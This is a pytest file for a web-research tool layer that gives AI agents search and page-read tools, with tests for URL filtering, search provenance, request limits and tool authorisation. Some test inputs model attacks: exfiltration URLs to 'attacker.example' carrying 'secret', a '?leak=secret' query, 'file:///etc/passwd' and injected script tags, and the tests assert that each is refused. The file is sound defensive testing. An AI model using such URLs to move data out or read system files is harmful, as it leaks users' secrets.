"""Web research for models: engines, provenance rule, campaign snapshots and native MCP wiring."""
import asyncio
import base64
import gzip
import json
from types import SimpleNamespace
from urllib.parse import quote

import pytest

from hpc_forest import codex_process, web_research
from hpc_forest.web_research import (
    MAX_SEARCHES_PER_REQUEST,
    WebError,
    WebResearchStore,
    _decompress,
    parse_result_page,
    proxy_setting,
    public_url,
    stackoverflow_page,
)
from hpc_forest.web_research_mcp import WEB_INSTRUCTIONS, WEB_TOOLS, WebResearchMCP

SESSION = "a" * 32


def ddg(url):
    return "//duckduckgo.com/l/?uddg=" + quote(url, safe="") + "&amp;rut=abc"


DDG_PAGE = f"""<html><head><style>.x{{}}</style><script>var a="<a href='https://evil.example/'>x</a>";</script></head>
<body><div class="result results_links result--ad"><h2 class="result__title">
<a class="result__a" href="https://duckduckgo.com/y.js?ad_domain=shop.example&amp;u3=x">Buy now</a></h2></div>
<div class="result results_links"><div class="links_main result__body"><h2 class="result__title">
<a rel="nofollow" class="result__a" href="{ddg('https://en.algorithmica.org/hpc/simd/')}">SIMD <b>Parallelism</b></a></h2>
<div class="result__extras"><a class="result__url" href="{ddg('https://en.algorithmica.org/hpc/simd/')}">en.algorithmica.org/hpc/simd</a></div>
<a class="result__snippet" href="{ddg('https://en.algorithmica.org/hpc/simd/')}">Vector <b>intrinsics</b> and auto-vectorization.</a></div></div>
<div class="result results_links"><h2 class="result__title">
<a rel="nofollow" class="result__a" href="{ddg('http://www.example.org/levenshtein?id=4')}">Bit-parallel Levenshtein</a></h2>
<a class="result__snippet" href="{ddg('http://www.example.org/levenshtein?id=4')}">Myers 1999 bit-vector algorithm.</a></div>
<a href="/html/?q=next&amp;s=30">Next</a></body></html>"""


def bing(url):
    return "https://www.bing.com/ck/a?!&amp;&amp;p=1&amp;u=a1" + base64.urlsafe_b64encode(url.encode()).decode().rstrip("=")


BING_PAGE = f"""<ol id="b_results"><li class="b_algo"><h2><a href="{bing('https://gcc.gnu.org/projects/tree-ssa/vectorization.html')}">
Auto-vectorization in GCC</a></h2><div class="b_caption"><p>The vectorizer is enabled by -O3.</p></div></li>
<li class="b_algo"><h2><a href="https://stackoverflow.com/questions/12345/openmp-false-sharing">OpenMP false sharing</a></h2>
<p>Pad per-thread counters to a cache line.</p></li></ol>
<footer><a href="https://go.microsoft.com/fwlink/?LinkId=1">Privacy</a>
<a href="https://login.live.com/login.srf?wa=wsignin1.0">Sign in</a></footer>"""


OPENALEX = {"results": [
    {"id": "https://openalex.org/W1", "doi": "https://doi.org/10.1145/316542.316550",
     "display_name": "A fast bit-vector algorithm for approximate string matching", "publication_year": 1999,
     "abstract_inverted_index": {"bit-vector": [1], "A": [0], "algorithm": [2]},
     "primary_location": {"landing_page_url": "https://dl.acm.org/doi/10.1145/316542.316550",
                          "source": {"display_name": "Journal of the ACM"}},
     "open_access": {"oa_url": None}, "cited_by_count": 700},
    {"id": "https://openalex.org/W2", "display_name": "No link", "primary_location": None},
]}

ARXIV = b"""<?xml version="1.0" encoding="UTF-8"?>
<feed xmlns="http://www.w3.org/2005/Atom"><entry><id>http://arxiv.org/abs/1705.01271v2</id>
<published>2017-05-03T00:00:00Z</published><title>Faster
 SIMD string matching</title><summary>We vectorize   edit distance.</summary></entry></feed>"""

STACK_SEARCH = {"items": [
    {"question_id": 8547778, "item_type": "question", "title": "Why is &quot;false sharing&quot; slow?",
     "excerpt": "Two threads <span class=\"highlight\">write</span> one cache line", "score": 40, "is_answered": True},
    {"question_id": 8547778, "answer_id": 8547993, "item_type": "answer", "title": "Why is false sharing slow?",
     "excerpt": "Pad to 64 bytes", "score": 55},
]}


def page(url, body, mime="text/html"):
    return {"url": url, "mime": mime, "charset": "utf8", "raw": body if isinstance(body, bytes) else body.encode()}


class FakeWeb:
    """Answer only known URLs; record every request."""

    def __init__(self, routes):
        self.routes, self.calls = routes, []

    def __call__(self, url, **kwargs):
        self.calls.append(url)
        for prefix, answer in self.routes.items():
            if url.startswith(prefix):
                if isinstance(answer, Exception):
                    raise answer
                body = answer(url) if callable(answer) else answer
                mime = "application/json" if isinstance(body, dict) else "text/html"
                if isinstance(body, dict):
                    body = json.dumps(body)
                if isinstance(body, bytes) and body.startswith(b"<?xml"):
                    mime = "application/atom+xml"
                return page(url, body, mime)
        raise WebError("offline: " + url)


def store_with(tmp_path, routes):
    fake = FakeWeb(routes)
    return WebResearchStore(tmp_path / "web", SESSION, get=fake, sleep=lambda _: None), fake


@pytest.mark.parametrize("url", [
    "file:///etc/passwd", "ftp://example.org/x", "https://localhost/", "https://intranet/",
    "https://user:pw@example.org/", "https://example.org:8443/", "https://printer.local/",
    "https://example.org/a\\b", "https://exa mple.org/",
])
def test_only_public_web_urls_are_accepted(url):
    with pytest.raises(WebError):
        public_url(url)


def test_public_url_upgrades_http_and_drops_fragments():
    assert public_url("http://Example.org/a%20b?x=1#frag") == "https://example.org/a%20b?x=1"
    assert public_url("https://example.org/caf\u00e9") == "https://example.org/caf%C3%A9"


def test_duckduckgo_results_unwrap_redirects_skip_ads_and_scripts():
    results = parse_result_page(DDG_PAGE, "https://html.duckduckgo.com/html/?q=simd", 10)
    assert [r["url"] for r in results] == ["https://en.algorithmica.org/hpc/simd/",
                                          "https://www.example.org/levenshtein?id=4"]
    assert results[0]["title"] == "SIMD Parallelism"
    assert "Vector intrinsics and auto-vectorization." in results[0]["snippet"]
    assert "en.algorithmica.org/hpc/simd" not in results[0]["snippet"]
    assert "Myers 1999" in results[1]["snippet"]


def test_bing_results_decode_wrapped_links_and_skip_engine_pages():
    results = parse_result_page(BING_PAGE, "https://www.bing.com/search?q=x", 10)
    assert [r["url"] for r in results] == ["https://gcc.gnu.org/projects/tree-ssa/vectorization.html",
                                          "https://stackoverflow.com/questions/12345/openmp-false-sharing"]
    assert "enabled by -O3" in results[0]["snippet"]


def test_web_search_falls_back_and_registers_readable_results(tmp_path):
    store, fake = store_with(tmp_path, {"https://html.duckduckgo.com/": WebError("HTTP 202"),
                                        "https://www.bing.com/search": BING_PAGE})
    result = store.search("auto vectorization gcc", request_id="T1")
    assert result["engines"] == ["bing"] and result["errors"][0]["engine"] == "duckduckgo"
    assert result["evidence_type"] == "untrusted_web_search" and not result["cached"]
    assert store.readable("http://gcc.gnu.org/projects/tree-ssa/vectorization.html#top")
    again = store.search("  auto   vectorization GCC ", request_id="T2")
    assert again["cached"] and again["results"] == result["results"]
    assert len(fake.calls) == 2


def test_failed_search_is_reported_and_not_cached(tmp_path):
    store, _ = store_with(tmp_path, {})
    with pytest.raises(WebError, match="No search engine answered"):
        store.search("loop tiling cache blocking")
    with store.connection() as db:
        assert db.execute("SELECT count(*) FROM searches").fetchone()[0] == 0


def test_papers_interleave_openalex_and_arxiv(tmp_path):
    store, _ = store_with(tmp_path, {"https://api.openalex.org/works": OPENALEX,
                                     "https://export.arxiv.org/api/query": ARXIV})
    result = store.search("bit-parallel edit distance", "papers")
    assert [(r["engine"], r["url"]) for r in result["results"]] == [
        ("openalex", "https://dl.acm.org/doi/10.1145/316542.316550"),
        ("arxiv", "https://arxiv.org/abs/1705.01271v2")]
    assert result["results"][0]["snippet"] == "A bit-vector algorithm" and result["results"][0]["year"] == 1999
    assert result["results"][1]["title"] == "Faster SIMD string matching"
    for url in ("https://doi.org/10.1145/316542.316550", "https://arxiv.org/pdf/1705.01271v2"):
        assert store.readable(url) == url


def test_arxiv_refuses_entity_declarations(tmp_path):
    store, _ = store_with(tmp_path, {"https://export.arxiv.org/": b'<?xml version="1.0"?><!DOCTYPE x [<!ENTITY a "b">]><feed/>'})
    with pytest.raises(WebError):
        web_research._arxiv(store._paced_get, "simd", 3)


def test_qa_search_and_stackoverflow_reads_use_the_public_api(tmp_path):
    question = {"items": [{"question_id": 8547778, "title": "Why is false sharing slow?", "score": 40,
                           "body": "<p>Two threads write <code>counter[i]</code>.</p>"}]}
    answers = {"items": [{"answer_id": 8547993, "score": 55, "is_accepted": True,
                          "body": "<p>Pad each counter to 64 bytes.</p><script>alert(1)</script>"}]}
    routes = {"https://api.stackexchange.com/2.3/search/excerpts": STACK_SEARCH,
              "https://api.stackexchange.com/2.3/questions/8547778/answers": answers,
              "https://api.stackexchange.com/2.3/questions/8547778?": question,
              "https://api.stackexchange.com/2.3/answers/8547993": {"items": [{"question_id": 8547778}]}}
    store, fake = store_with(tmp_path, routes)
    result = store.search("false sharing openmp", "qa")
    assert [r["url"] for r in result["results"]] == ["https://stackoverflow.com/questions/8547778",
                                                    "https://stackoverflow.com/a/8547993"]
    assert result["results"][0]["title"] == 'Why is "false sharing" slow?'
    text = store.read("https://stackoverflow.com/a/8547993")["text"]
    assert "Question: Why is false sharing slow?" in text and "Pad each counter to 64 bytes." in text
    assert "accepted" in text and "alert" not in text
    assert not any(call.startswith("https://stackoverflow.com") for call in fake.calls)
    assert stackoverflow_page(fake, "https://example.org/questions/1") is None


def test_reading_requires_search_provenance_then_follows_page_links(tmp_path):
    article = """<html><head><title>SIMD</title></head><body><p>Use AVX2 to process 32 bytes.</p>
    <a href="/hpc/simd/reduction/">Reductions</a><a href="https://other.example/blog?id=7#x">Blog</a></body></html>"""
    routes = {"https://html.duckduckgo.com/": DDG_PAGE,
              "https://en.algorithmica.org/hpc/simd/reduction/": "<p>Horizontal sums.</p>",
              "https://en.algorithmica.org/hpc/simd/": article}
    store, fake = store_with(tmp_path, routes)
    with pytest.raises(WebError, match="search first"):
        store.read("https://en.algorithmica.org/hpc/simd/")
    with pytest.raises(WebError, match="search first"):
        store.read("https://attacker.example/collect?data=secret")
    with pytest.raises(WebError, match="search first"):
        store.read("https://gcc.gnu.org/onlinedocs/gcc/Optimize-Options.html?leak=secret")
    store.search("simd parallelism")
    first = store.read("https://en.algorithmica.org/hpc/simd/", request_id="T1")
    assert first["title"] == "SIMD" and "AVX2" in first["text"] and first["evidence_type"] == "untrusted_web_page"
    assert {link["url"] for link in first["links"]} == {"https://en.algorithmica.org/hpc/simd/reduction/",
                                                       "https://other.example/blog?id=7"}
    assert "Horizontal sums." in store.read("https://en.algorithmica.org/hpc/simd/reduction/")["text"]
    found = store.find("https://en.algorithmica.org/hpc/simd/", "avx2 bytes")
    assert found["results"][0]["excerpt"].startswith("SIMD") or "AVX2" in found["results"][0]["excerpt"]
    assert found["matching_links"] == []
    calls = len(fake.calls)
    store.read("https://en.algorithmica.org/hpc/simd/", start_line=2, line_count=1)
    assert len(fake.calls) == calls  # The first snapshot is shared by every tree.


def test_per_request_limits_bound_searches_and_pages(tmp_path, monkeypatch):
    store, _ = store_with(tmp_path, {"https://html.duckduckgo.com/": DDG_PAGE,
                                     "https://en.algorithmica.org/": "<p>a</p>", "https://www.example.org/": "<p>b</p>"})
    for _ in range(MAX_SEARCHES_PER_REQUEST):
        store.audit("T1", "search", {"arguments": {}, "result": {"ok": True}})
    with pytest.raises(WebError, match="Search limit"):
        store.search("another query", request_id="T1")
    store.search("simd", request_id="T2")
    monkeypatch.setattr(web_research, "MAX_URLS_PER_REQUEST", 1)
    store.read("https://en.algorithmica.org/hpc/simd/", request_id="T3")
    store.audit("T3", "read", {"arguments": {}, "result": {"ok": True, "url": "https://en.algorithmica.org/hpc/simd/"}})
    with pytest.raises(WebError, match="Page limit"):
        store.read("https://www.example.org/levenshtein?id=4", request_id="T3")
    store.read("https://www.example.org/levenshtein?id=4", request_id="T4")


def test_query_bounds_and_sources_are_checked(tmp_path):
    store, _ = store_with(tmp_path, {})
    for query in ("x", "y" * 301, " ".join(["w"] * 41)):
        with pytest.raises(WebError, match="focused query"):
            store.search(query)
    with pytest.raises(WebError, match="source must be"):
        store.search("loop tiling", "code")


def test_store_belongs_to_one_campaign(tmp_path):
    WebResearchStore(tmp_path / "web", SESSION)
    with pytest.raises(ValueError, match="another campaign"):
        WebResearchStore(tmp_path / "web", "b" * 32)


def test_gzip_is_bounded_and_unknown_encodings_refused():
    raw = gzip.compress(b"x" * 1000)
    assert _decompress(raw, "gzip", 1000) == b"x" * 1000
    with pytest.raises(WebError, match="size bound"):
        _decompress(raw, "gzip", 999)
    with pytest.raises(WebError):
        _decompress(raw, "br", 1000)


def test_proxy_setting_is_explicit_and_without_credentials():
    assert proxy_setting({}) is None
    assert proxy_setting({"https_proxy": "http://proxy.example:3128"}) == ("proxy.example", 3128)
    assert proxy_setting({"https_proxy": "http://proxy.example:3128", "FOREST_WEB_PROXY": "direct"}) is None
    assert proxy_setting({"FOREST_WEB_PROXY": "relay.example:8080"}) == ("relay.example", 8080)
    with pytest.raises(WebError):
        proxy_setting({"FOREST_WEB_PROXY": "http://user:pw@relay.example:8080"})


def test_pacing_spaces_calls_to_one_engine_across_processes(tmp_path):
    slept = []
    store = WebResearchStore(tmp_path / "web", SESSION, get=FakeWeb({}), sleep=slept.append)
    store._pace("https://html.duckduckgo.com/html/?q=a")
    store._pace("https://html.duckduckgo.com/html/?q=b")
    store._pace("https://example.org/")
    assert len(slept) == 1 and 1.5 < slept[0] <= 2.0


@pytest.mark.parametrize("server,tool,enabled,forbidden", [
    ("hpc_web", "web_search", True, False), ("hpc_web", "web_read", True, False),
    ("hpc_web", "web_find", True, False), ("hpc_web", "web_search", False, True),
    ("hpc_web", "shell", True, True), ("other", "web_search", True, True),
])
def test_only_the_three_web_tools_are_authorized(tmp_path, server, tool, enabled, forbidden):
    log = tmp_path / "native.jsonl"
    log.write_text("\n".join(json.dumps(event) for event in [
        {"type": "item.completed", "item": {"id": "call", "type": "mcp_tool_call", "server": server,
                                            "tool": tool, "status": "completed"}},
        {"type": "turn.completed", "usage": {"input_tokens": 12, "output_tokens": 3}},
    ]))
    usage, bad = codex_process.usage_from_events(log, allow_web=enabled)
    assert bad is forbidden and usage["tokens"] == 15


def test_web_server_discovery_is_allowed_only_when_bound():
    item = {"server": "hpc_web", "tool": "list_mcp_resources", "arguments": {"server": "hpc_web"},
            "status": "completed"}
    assert codex_process.authorized_discovery(item, romeo=False, documentation=False, web=True)
    assert not codex_process.authorized_discovery(item, romeo=False, documentation=True, web=False)


def test_command_binds_web_server_with_instructions(tmp_path, monkeypatch):
    pytest.importorskip("mcp")
    from test_mother_conversation import request_for

    from hpc_forest.codex_conversation import first_turn

    binding = WebResearchMCP.bind(tmp_path / "web", SESSION)
    monkeypatch.setattr(codex_process, "shutil", SimpleNamespace(which=lambda _: "codex.exe"))
    request = request_for(first_turn())
    request.update(nonce="b" * 32, messages=[{"role": "system", "content": "Planning"},
                                           {"role": "user", "content": "Subject"}],
                   schema={"type": "object"}, token_policy="observe-only")
    command = codex_process.command_for(request, tmp_path / "plan", web_mcp=binding)
    assert "mcp_servers.hpc_web.required=true" in command
    assert 'mcp_servers.hpc_web.enabled_tools=["web_search", "web_read", "web_find"]' in command
    assert "features.code_mode_host=true" in command and 'web_search="disabled"' in command
    arguments = json.loads(command[command.index(next(c for c in command if c.startswith("mcp_servers.hpc_web.args=")))]
                           .split("=", 1)[1])
    assert arguments[arguments.index("--request-id") + 1] == "b" * 32
    assert WEB_INSTRUCTIONS.strip() in (tmp_path / "plan/instructions.txt").read_text()
    assert binding.receipt()["queries_leave_cluster"] is True


def test_active_control_and_plan_review_never_receive_web_tools(tmp_path, monkeypatch):
    seen = []
    monkeypatch.setattr(codex_process, "check_dependencies", lambda *args: {})
    monkeypatch.setattr(codex_process, "validate_control_request", lambda request: None)
    monkeypatch.setattr(codex_process, "_invoke", lambda *args: seen.append(args[-1]) or {})
    request = {"active_control": {"kind": "analyst"}, "expires_at": 1e12, "deadline_policy": "hard",
               "model": "gpt-6-luna"}
    codex_process.run_codex(request, "1" * 64, tmp_path, tmp_path / "receipt.json", set(), web_mcp=object())
    assert seen == [None]


def test_real_stdio_client_reads_shared_campaign_snapshots(tmp_path):
    mcp = pytest.importorskip("mcp")
    pytest.importorskip("pypdf")
    from mcp.client.stdio import stdio_client

    root = tmp_path / "web"
    binding = WebResearchMCP.bind(root, SESSION)
    store, _ = store_with(tmp_path, {"https://html.duckduckgo.com/": DDG_PAGE,
                                     "https://en.algorithmica.org/hpc/simd/": "<title>SIMD</title><p>AVX2 lanes.</p>"})
    store.search("simd parallelism")
    store.read("https://en.algorithmica.org/hpc/simd/")

    async def research(request_id):
        overrides = binding.overrides(request_id)
        parameters = mcp.StdioServerParameters(command=overrides["mcp_servers.hpc_web.command"],
                                               args=overrides["mcp_servers.hpc_web.args"])
        async with stdio_client(parameters) as streams, mcp.ClientSession(*streams) as client:
            await client.initialize()
            tools = await client.list_tools()
            assert {tool.name for tool in tools.tools} == set(WEB_TOOLS)
            assert all(tool.annotations.readOnlyHint for tool in tools.tools)
            search = await client.call_tool("web_search", {"query": "simd parallelism"})
            assert search.structuredContent["ok"] and search.structuredContent["cached"]
            refused = await client.call_tool("web_read", {"url": "https://attacker.example/?q=secret"})
            assert refused.structuredContent == {"ok": False, "error": refused.structuredContent["error"]}
            page = await client.call_tool("web_read", {"url": "https://en.algorithmica.org/hpc/simd/"})
            assert page.structuredContent["ok"] and "AVX2 lanes." in page.structuredContent["text"]
            return page.structuredContent["raw_sha256"]

    async def run():
        return await asyncio.gather(research("mother-planning"), research("T1"))

    assert len(set(asyncio.run(run()))) == 1
    with store.connection() as db:
        rows = db.execute("SELECT request_id, action, payload FROM accesses ORDER BY time").fetchall()
    assert {row[0] for row in rows} >= {"mother-planning", "T1"}
    refusals = [json.loads(row[2]) for row in rows if row[1] == "read" and "attacker" in row[2]]
    assert refusals and all(not item["result"]["ok"] for item in refusals)


def test_official_references_are_readable_without_a_search(tmp_path):
    url = "https://gcc.gnu.org/onlinedocs/gcc-11.5.0/gcc/x86-Function-Attributes.html"
    store, fake = store_with(tmp_path, {url: "<title>x86 Function Attributes</title><p>target(\"avx2,fma\")</p>"})
    found = store.find(url, "target avx2 fma")
    assert found["results"] and found["url"] == url and fake.calls == [url]
